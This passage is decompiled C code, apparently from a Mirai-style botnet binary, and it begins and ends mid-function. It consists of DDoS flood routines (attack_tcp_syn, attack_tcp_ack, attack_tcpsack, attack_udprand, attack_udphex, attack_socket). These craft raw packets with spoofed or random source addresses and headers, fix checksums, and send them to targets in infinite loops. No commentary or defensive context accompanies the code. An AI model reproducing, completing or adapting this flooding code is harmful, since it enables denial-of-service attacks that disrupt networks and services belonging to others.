        *(undefined1 **)((int)local_4c + (int)local_30 * 4) = puVar10;
        *puVar10 = 0x45;
        *(undefined2 *)(puVar10 + 2) = (undefined2)local_38;
        *(ushort *)(puVar10 + 4) = uVar4 << 8 | uVar4 >> 8;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar10 + 6) = 0x40;
        }
        puVar10[0x19] = uVar1;
        puVar10[0x20] = uVar2;
        puVar10[9] = 0x2f;
        *(int *)(puVar10 + 0xc) = local_50;
        *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)((int)local_30 * 0x18 + param_2 + 0x10);
        *(undefined2 *)(puVar10 + 0x16) = 8;
        puVar10[0x18] = 0x45;
        *(undefined2 *)(puVar10 + 0x1a) = (undefined2)local_34;
        uVar11 = ~(uint)uVar4;
        *(ushort *)(puVar10 + 0x1c) = (ushort)((uVar11 & 0xff) << 8) | (ushort)(uVar11 >> 8) & 0xff;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar10 + 0x1e) = 0x40;
        }
        puVar10[0x21] = 0x11;
        local_30 = puVar10;
        iVar8 = rand_next();
        *(int *)(local_30 + 0x24) = iVar8;
        if (local_40 == 0) {
          iVar8 = 0x3ff - iVar8;
        }
        else {
          iVar8 = *(int *)(local_30 + 0x10);
        }
        *(int *)(local_30 + 0x28) = iVar8;
        local_58[0] = local_58[0] + 1;
        *(ushort *)(local_30 + 0x2c) =
             (ushort)((local_48 & 0xff) << 8) | (ushort)(local_48 >> 8) & 0xff;
        *(ushort *)(local_30 + 0x2e) =
             (ushort)((local_44 & 0xff) << 8) | (ushort)(local_44 >> 8) & 0xff;
        *(ushort *)(local_30 + 0x30) =
             (ushort)((uVar12 + 8 & 0xff) << 8) | (ushort)(uVar12 + 8 >> 8) & 0xff;
      }
      cVar3 = (char)local_3c;
      local_38 = uVar7 + 0x34;
      local_3c = uVar7 + 8;
      do {
        for (local_58[0] = 0; local_58[0] < (int)param_1; local_58[0] = local_58[0] + 1) {
          __buf = *(void **)((int)local_4c + local_58[0] * 4);
          local_34 = (int)__buf + 0x18;
          iVar8 = local_58[0] * 0x18 + param_2;
          if (*(byte *)(iVar8 + 0x14) < 0x20) {
            uVar12 = *(uint *)(iVar8 + 0x10);
            local_34 = (((uVar12 >> 0x10) << 0x18 | (uVar12 >> 0x18) << 0x10) >> 0x10) +
                       ((uVar12 & 0xff) << 8 | uVar12 >> 8 & 0xff) * 0x10000;
            uVar12 = rand_next();
            uVar12 = (uVar12 >> (*(byte *)(local_58[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_34;
            *(uint *)((int)__buf + 0x10) =
                 (((uVar12 >> 0x10) << 0x18 | (uVar12 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar12 & 0xff) << 8 | uVar12 >> 8 & 0xff) * 0x10000;
          }
          if (local_50 == -1) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar9;
          }
          if (uVar4 == 0xffff) {
            sVar5 = rand_next();
            *(short *)((int)__buf + 4) = sVar5;
            *(short *)((int)__buf + 0x1c) = 999 - sVar5;
          }
          if (local_48 == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar6;
          }
          if (local_44 == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar6;
          }
          if (local_40 == 0) {
            uVar9 = rand_next();
          }
          else {
            uVar9 = *(undefined4 *)((int)__buf + 0x10);
          }
          *(undefined4 *)((int)__buf + 0x28) = uVar9;
          if (cVar3 != '\0') {
            rand_str((int)__buf + 0x34,uVar7);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x22) = 0;
          uVar6 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x22) = uVar6;
          *(undefined2 *)((int)__buf + 0x32) = 0;
          uVar6 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),local_3c);
          *(undefined2 *)((int)__buf + 0x32) = uVar6;
          __addr = (sockaddr *)(local_58[0] * 0x18 + param_2);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          __addr->sa_family = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,__buf,local_38,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_socket @ 004029b0 ----
void attack_socket(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  void *__s;
  uint *puVar3;
  uint *puVar4;
  int *piVar5;
  int iVar6;
  ssize_t sVar7;
  uint __n;
  longlong lVar8;
  uint local_2fc0 [3000];
  uint auStack_e0 [32];
  sockaddr local_60;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  socklen_t local_40;
  int local_3c;
  undefined4 *local_38;
  int *local_34;
  socklen_t *local_30;
  sockaddr *local_2c;
  
  uVar1 = attack_get_opt_int(param_3,param_4,0,0x200);
  __n = uVar1 & 0xffff;
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  __s = malloc(uVar1 & 0xffff);
  local_60.sa_family = 2;
  local_60.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  local_60.sa_data._0_2_ = (ushort)((uVar2 & 0xff) << 8) | (ushort)(uVar2 >> 8) & 0xff;
  memset(__s,0,uVar1 & 0xffff);
  puVar3 = local_2fc0;
  do {
    *puVar3 = 0xffffffff;
    puVar4 = puVar3 + 3;
    puVar3[1] = 0;
    puVar3[2] = 0;
    puVar3 = puVar4;
  } while (puVar4 != auStack_e0);
  local_38 = &local_50;
  local_34 = &local_3c;
  do {
    local_3c = 0;
    local_40 = 4;
    local_30 = &local_40;
    local_2c = &local_60;
    puVar3 = local_2fc0;
    do {
      uVar1 = puVar3[1];
      if (uVar1 == 1) {
        memset(auStack_e0,0,0x80);
        uVar2 = *puVar3;
        local_44 = 0;
        local_4c = 0;
        uVar1 = uVar2 + 0x1f;
        if (-1 < (int)uVar2) {
          uVar1 = uVar2;
        }
        auStack_e0[(int)uVar1 >> 5] = 1 << (uVar2 & 0x1f);
        local_48 = 10;
        local_50 = 0;
        iVar6 = __select64(uVar2 + 1,0,auStack_e0,0,local_38);
        if (iVar6 == 1) {
          getsockopt(uVar2,0xffff,0x1007,local_34,local_30);
          if (local_3c == 0) {
            puVar3[1] = 2;
          }
          else {
LAB_00402c84:
            close(uVar2);
            puVar3[1] = 0;
LAB_00402ba0:
            puVar3[2] = 0;
          }
        }
        else {
          if (iVar6 == -1) {
            close(uVar2);
            puVar3[1] = 0;
            puVar3[2] = 0;
          }
          uVar1 = puVar3[2];
          lVar8 = __time64(0);
          if ((0xffffffff < lVar8) ||
             (((int)((ulonglong)lVar8 >> 0x20) == 0 && (uVar1 + 5 < (uint)lVar8))))
          goto LAB_00402c84;
        }
      }
      else if (uVar1 == 2) {
        if (__n == 1) {
          iVar6 = rand();
          __n = iVar6 % 400 + 500U & 0xffff;
        }
        rand_str(__s,__n);
        uVar2 = *puVar3;
        sVar7 = send(uVar2,__s,__n,0x4000);
        if ((sVar7 == -1) && (piVar5 = __errno_location(), *piVar5 != 0xb)) goto LAB_00402c84;
      }
      else if (uVar1 == 0) {
        uVar1 = socket(2,2,0);
        *puVar3 = uVar1;
        if (uVar1 != 0xffffffff) {
          uVar2 = fcntl64(uVar1,3,0);
          fcntl64(uVar1,4,uVar2 | 0x80);
          piVar5 = __errno_location();
          *piVar5 = 0;
          iVar6 = connect(uVar1,local_2c,0x10);
          if ((iVar6 != -1) || (*piVar5 != 0x96)) {
            close(uVar1);
            goto LAB_00402ba0;
          }
          puVar3[1] = 1;
          uVar1 = __time64(0);
          puVar3[2] = uVar1;
        }
      }
      puVar3 = puVar3 + 3;
    } while (puVar3 != auStack_e0);
  } while( true );
}

// ---- attack_tcp_syn @ 00402d8c ----

void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  uint uVar6;
  int iVar7;
  int __fd;
  int iVar8;
  undefined4 uVar9;
  sockaddr *__addr;
  undefined1 *puVar10;
  uint uVar11;
  uint uVar12;
  void *__buf;
  int local_68 [2];
  uint local_60;
  void *local_5c;
  uint local_58;
  int local_54;
  uint local_50;
  int local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  int local_30;
  
  local_5c = calloc(param_1,4);
  uVar6 = attack_get_opt_int(param_3,param_4,2,0);
  uVar2 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_58 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_54 = attack_get_opt_int(param_3,param_4,5,1);
  local_50 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_4c = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_48 = attack_get_opt_int(param_3,param_4,0xc,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_40 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_3c = attack_get_opt_int(param_3,param_4,0xf,1);
  local_38 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar7 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a53a0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_68[0] = 1;
    iVar8 = setsockopt(__fd,0,3,local_68,4);
    uVar12 = local_50;
    if (iVar8 != -1) {
      local_34 = uVar6 & 0xff;
      uVar1 = (ushort)local_50;
      uVar6 = local_50 & 0xffff;
      local_68[0] = 0;
      local_58 = local_58 & 0xff;
      local_54 = (int)(char)local_54;
      local_50 = (local_60 & 0xff) << 8 | local_60 >> 8 & 0xff;
      local_38 = (local_38 & 1) << 8 | 0xa0;
      while (local_68[0] < (int)param_1) {
        local_30 = local_68[0];
        puVar10 = (undefined1 *)calloc(0x80,1);
        *(undefined1 **)((int)local_5c + local_30 * 4) = puVar10;
        *puVar10 = 0x45;
        puVar10[1] = (char)local_34;
        *(undefined2 *)(puVar10 + 2) = 0x3c00;
        *(ushort *)(puVar10 + 4) = uVar2 << 8 | uVar2 >> 8;
        puVar10[8] = (char)local_58;
        if (local_54 != 0) {
          *(undefined2 *)(puVar10 + 6) = 0x40;
        }
        *(int *)(puVar10 + 0xc) = iVar7;
        puVar10[9] = 6;
        *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)(local_30 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar10 + 0x14) = (ushort)((uVar12 & 0xff) << 8) | uVar1 >> 8;
        *(ushort *)(puVar10 + 0x16) = uVar3 << 8 | uVar3 >> 8;
        *(uint *)(puVar10 + 0x18) = local_50;
        *(ushort *)(puVar10 + 0x20) =
             (ushort)local_38 | (ushort)((local_3c & 1) << 9) | (ushort)((local_40 & 1) << 10) |
             (ushort)((local_44 & 1) << 0xb) | (ushort)((local_48 & 1) << 0xc) | (uVar4 & 1) << 0xd
             | *(ushort *)(puVar10 + 0x20) & 0xc00f;
        *(undefined2 *)(puVar10 + 0x28) = 0x402;
        uVar11 = rand_next();
        uVar11 = (uVar11 & 0xf) + 0x578;
        *(ushort *)(puVar10 + 0x2a) = (ushort)((uVar11 & 0xff) << 8) | (ushort)(uVar11 >> 8);
        *(undefined4 *)(puVar10 + 0x2c) = 0xa080204;
        uVar9 = rand_next();
        *(undefined4 *)(puVar10 + 0x30) = uVar9;
        *(undefined4 *)(puVar10 + 0x34) = 0;
        local_68[0] = local_68[0] + 1;
        *(undefined4 *)(puVar10 + 0x38) = 0x6030301;
      }
      local_58 = (uint)(char)uVar4;
      do {
        for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
          __buf = *(void **)((int)local_5c + local_68[0] * 4);
          local_54 = (int)__buf + 0x14;
          iVar8 = local_68[0] * 0x18 + param_2;
          if (*(byte *)(iVar8 + 0x14) < 0x20) {
            uVar12 = *(uint *)(iVar8 + 0x10);
            local_54 = (((uVar12 >> 0x10) << 0x18 | (uVar12 >> 0x18) << 0x10) >> 0x10) +
                       ((uVar12 & 0xff) << 8 | uVar12 >> 8 & 0xff) * 0x10000;
            uVar12 = rand_next();
            uVar12 = (uVar12 >> (*(byte *)(local_68[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_54;
            *(uint *)((int)__buf + 0x10) =
                 (((uVar12 >> 0x10) << 0x18 | (uVar12 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar12 & 0xff) << 8 | uVar12 >> 8 & 0xff) * 0x10000;
          }
          if (iVar7 == -1) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar9;
          }
          if (uVar2 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (uVar6 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar5;
          }
          if (uVar3 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar5;
          }
          if (local_60 == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar9;
          }
          if (local_4c == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar9;
          }
          if (local_58 != 0) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar5;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar5;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar5;
          __addr = (sockaddr *)(local_68[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_ack @ 00403400 ----

void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  int iVar6;
  int iVar7;
  int __fd;
  int iVar8;
  undefined4 uVar9;
  sockaddr *__addr;
  undefined1 *puVar10;
  uint uVar11;
  void *__buf;
  int local_70 [2];
  uint local_68;
  void *local_64;
  uint local_60;
  uint local_5c;
  uint local_58;
  int local_54;
  uint local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  undefined4 local_3c;
  int local_38;
  ushort local_34;
  undefined1 *local_30;
  undefined1 *local_2c;
  
  local_64 = calloc(param_1,4);
  local_60 = attack_get_opt_int(param_3,param_4,2,0);
  uVar1 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_5c = attack_get_opt_int(param_3,param_4,4,0x40);
  local_58 = attack_get_opt_int(param_3,param_4,5,0);
  uVar2 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_68 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_54 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  local_50 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_4c = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar4 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_48 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xf,0);
  local_40 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar6 = attack_get_opt_int(param_3,param_4,0,0x200);
  local_3c = attack_get_opt_int(param_3,param_4,1,1);
  iVar7 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a53a0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_70[0] = 1;
    iVar8 = setsockopt(__fd,0,3,local_70,4);
    if (iVar8 != -1) {
      local_60 = local_60 & 0xff;
      local_5c = local_5c & 0xff;
      local_58 = (uint)(char)local_58;
      local_38 = (int)(char)uVar4;
      local_34 = (ushort)((iVar6 + 0x28U & 0xff) << 8) | (ushort)(iVar6 + 0x28U >> 8) & 0xff;
      local_40 = (local_40 & 1) << 8 | 0x50;
      for (local_70[0] = 0; local_70[0] < (int)param_1; local_70[0] = local_70[0] + 1) {
        local_30 = (undefined1 *)local_70[0];
        puVar10 = (undefined1 *)calloc(0x5e6,1);
        *(undefined1 **)((int)local_64 + (int)local_30 * 4) = puVar10;
        *puVar10 = 0x45;
        puVar10[1] = (char)local_60;
        *(ushort *)(puVar10 + 2) = local_34;
        *(ushort *)(puVar10 + 4) = uVar1 << 8 | uVar1 >> 8;
        puVar10[8] = (char)local_5c;
        local_2c = puVar10 + 0x28;
        if (local_58 != 0) {
          *(undefined2 *)(puVar10 + 6) = 0x40;
        }
        *(int *)(puVar10 + 0xc) = iVar7;
        puVar10[9] = 6;
        *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)((int)local_30 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar10 + 0x14) = uVar2 << 8 | uVar2 >> 8;
        *(ushort *)(puVar10 + 0x16) = uVar3 << 8 | uVar3 >> 8;
        *(uint *)(puVar10 + 0x18) = (local_68 & 0xff) << 8 | local_68 >> 8 & 0xff;
        *(ushort *)(puVar10 + 0x20) =
             (ushort)local_40 | (ushort)((local_44 & 1) << 9) | (ushort)((local_48 & 1) << 10) |
             (uVar4 & 1) << 0xb | (ushort)((local_4c & 1) << 0xc) | (ushort)((local_50 & 1) << 0xd)
             | *(ushort *)(puVar10 + 0x20) & 0xc00f;
        local_30 = puVar10;
        uVar5 = rand_next();
        *(undefined2 *)(local_30 + 0x22) = uVar5;
        if (local_38 != 0) {
          *(ushort *)(local_30 + 0x20) = *(ushort *)(local_30 + 0x20) & 0xf7ff | 0x800;
        }
        rand_str(local_2c,iVar6);
      }
      local_60 = (uint)(char)local_3c;
      local_5c = iVar6 + 0x14;
      local_58 = (local_5c & 0xff) << 8 | local_5c >> 8 & 0xff;
      local_50 = iVar6 + 0x28;
      do {
        for (local_70[0] = 0; local_70[0] < (int)param_1; local_70[0] = local_70[0] + 1) {
          __buf = *(void **)((int)local_64 + local_70[0] * 4);
          local_4c = (int)__buf + 0x14;
          iVar8 = local_70[0] * 0x18 + param_2;
          if (*(byte *)(iVar8 + 0x14) < 0x20) {
            uVar11 = *(uint *)(iVar8 + 0x10);
            local_4c = (((uVar11 >> 0x10) << 0x18 | (uVar11 >> 0x18) << 0x10) >> 0x10) +
                       ((uVar11 & 0xff) << 8 | uVar11 >> 8 & 0xff) * 0x10000;
            uVar11 = rand_next();
            uVar11 = (uVar11 >> (*(byte *)(local_70[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_4c;
            *(uint *)((int)__buf + 0x10) =
                 (((uVar11 >> 0x10) << 0x18 | (uVar11 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar11 & 0xff) << 8 | uVar11 >> 8 & 0xff) * 0x10000;
          }
          if (iVar7 == -1) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar9;
          }
          if (uVar1 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (uVar2 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar5;
          }
          if (uVar3 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar5;
          }
          if (local_68 == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar9;
          }
          if (local_54 == 0xffff) {
            uVar9 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar9;
          }
          if (local_60 != 0) {
            rand_str((int)__buf + 0x28,iVar6);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar5;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,local_58,local_5c);
          *(undefined2 *)((int)__buf + 0x24) = uVar5;
          __addr = (sockaddr *)(local_70[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_50,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcpstream @ 00403af4 ----

void attack_tcpstream(void)

{
  attack_tcp_ack();
  return;
}

// ---- attack_udprand @ 00403b0c ----

void attack_udprand(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  void *pvVar4;
  uint uVar5;
  undefined *__buf;
  int __fd;
  uint uVar6;
  size_t sVar7;
  int iVar8;
  size_t __n;
  sockaddr local_48;
  undefined4 local_38;
  sockaddr *local_34;
  int local_30;
  
  pvVar4 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,0,0x400);
  local_38 = attack_get_opt_int(param_3,param_4,1,1);
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (uVar2 == 0xffff) {
    uVar2 = rand_next();
  }
  else {
    uVar2 = uVar2 << 8 | uVar2 >> 8;
  }
  local_34 = &local_48;
  iVar8 = 0;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      __n = 0x32;
      if ((char)local_38 == '\0') {
        __buf = PTR_LAB_004a5340 + 0x54d0;
      }
      else {
        __n = uVar5 & 0xffff;
        __buf = (undefined *)malloc((uVar5 & 0xffff) + 1);
        rand_str(__buf,uVar5 & 0xffff);
      }
      do {
        for (sVar7 = 0; param_1 != sVar7; sVar7 = sVar7 + 1) {
          send(*(int *)((int)pvVar4 + sVar7 * 4),__buf,__n,0x4000);
        }
      } while( true );
    }
    uVar3 = uVar1 << 8 | uVar1 >> 8;
    if (uVar1 == 0xffff) {
      uVar3 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar3;
    __fd = socket(2,1,0);
    *(int *)((int)pvVar4 + iVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_data._0_2_ = uVar2;
    local_48.sa_family = 2;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    bind(__fd,local_34,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar6._0_2_ = param_2[1].sa_family;
      uVar6._2_1_ = param_2[1].sa_data[0];
      uVar6._3_1_ = param_2[1].sa_data[1];
      local_30 = (((uVar6 >> 0x10) << 0x18 | (uVar6 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar6 & 0xff) << 8 | uVar6 >> 8 & 0xff) * 0x10000;
      uVar6 = rand_next();
      uVar6 = (uVar6 >> ((byte)param_2[1].sa_data[2] & 0x1f)) + local_30;
      *(uint *)(param_2->sa_data + 2) =
           (((uVar6 >> 0x10) << 0x18 | (uVar6 >> 0x18) << 0x10) >> 0x10) +
           ((uVar6 & 0xff) << 8 | uVar6 >> 8 & 0xff) * 0x10000;
    }
    connect(__fd,param_2,0x10);
    iVar8 = iVar8 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_udphex @ 00403dd0 ----

void attack_udphex(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  int __fd;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  uint uVar10;
  sockaddr local_48;
  uint local_38;
  undefined4 local_34;
  uint local_30;
  sockaddr *local_2c;
  
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_38 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  local_34 = attack_get_opt_int(param_3,param_4,1,1);
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (uVar2 == 0xffff) {
    uVar2 = rand_next();
  }
  else {
    uVar2 = uVar2 << 8 | uVar2 >> 8;
  }
  local_30 = (uVar6 & 0xff) << 8 | (uVar6 & 0xffff) >> 8;
  iVar8 = 0;
  local_2c = &local_48;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      cVar1 = (char)local_34;
      uVar6 = local_38 & 0xffff;
      do {
        for (iVar8 = 0; iVar8 != param_1 << 2; iVar8 = iVar8 + 4) {
          pvVar9 = *(void **)((int)pvVar4 + iVar8);
          if (cVar1 != '\0') {
            rand_str(pvVar9,uVar6);
          }
          send(*(int *)((int)pvVar5 + iVar8),pvVar9,uVar6,0x4000);
        }
      } while( true );
    }
    rand();
    pvVar9 = calloc(0xffff,1);
    *(void **)((int)pvVar4 + iVar8 * 4) = pvVar9;
    uVar3 = (undefined2)local_30;
    if ((uVar6 & 0xffff) == 0xffff) {
      uVar3 = rand_next();
    }
    *(undefined2 *)param_2->sa_data = uVar3;
    __fd = socket(2,1,0);
    *(int *)((int)pvVar5 + iVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_data._0_2_ = uVar2;
    local_48.sa_family = 2;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    bind(__fd,local_2c,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar10._0_2_ = param_2[1].sa_family;
      uVar10._2_1_ = param_2[1].sa_data[0];
      uVar10._3_1_ = param_2[1].sa_data[1];
      uVar7 = rand_next();
      uVar7 = (uVar7 >> ((byte)param_2[1].sa_data[2] & 0x1f)) +
              (((uVar10 >> 0x10) << 0x18 | (uVar10 >> 0x18) << 0x10) >> 0x10) +
              ((uVar10 & 0xff) << 8 | uVar10 >> 8 & 0xff) * 0x10000;
      *(uint *)(param_2->sa_data + 2) =
           (((uVar7 >> 0x10) << 0x18 | (uVar7 >> 0x18) << 0x10) >> 0x10) +
           ((uVar7 & 0xff) << 8 | uVar7 >> 8 & 0xff) * 0x10000;
    }
    connect(__fd,param_2,0x10);
    iVar8 = iVar8 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_tcpsack @ 004040b0 ----

void attack_tcpsack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  uint uVar6;
  int iVar7;
  int __fd;
  int iVar8;
  undefined4 uVar9;
  sockaddr *__addr;
  undefined1 *puVar10;
  uint uVar11;
  uint uVar12;
  void *__buf;
  int local_68 [2];
  uint local_60;
  void *local_5c;
  uint local_58;
  int local_54;
  uint local_50;
  int local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  int local_30;
  
  local_5c = calloc(param_1,4);
  uVar6 = attack_get_opt_int(param_3,param_4,2,0);
  uVar2 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_58 = attack_get_opt_int(param_3,param_4,4,0x40);
  local_54 = attack_get_opt_int(param_3,param_4,5,1);
  local_50 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_60 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_4c = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_48 = attack_get_opt_int(param_3,param_4,0xc,0);
  local_44 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_40 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_3c = attack_get_opt_int(param_3,param_4,0xf,0);
  local_38 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar7 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a53a0);
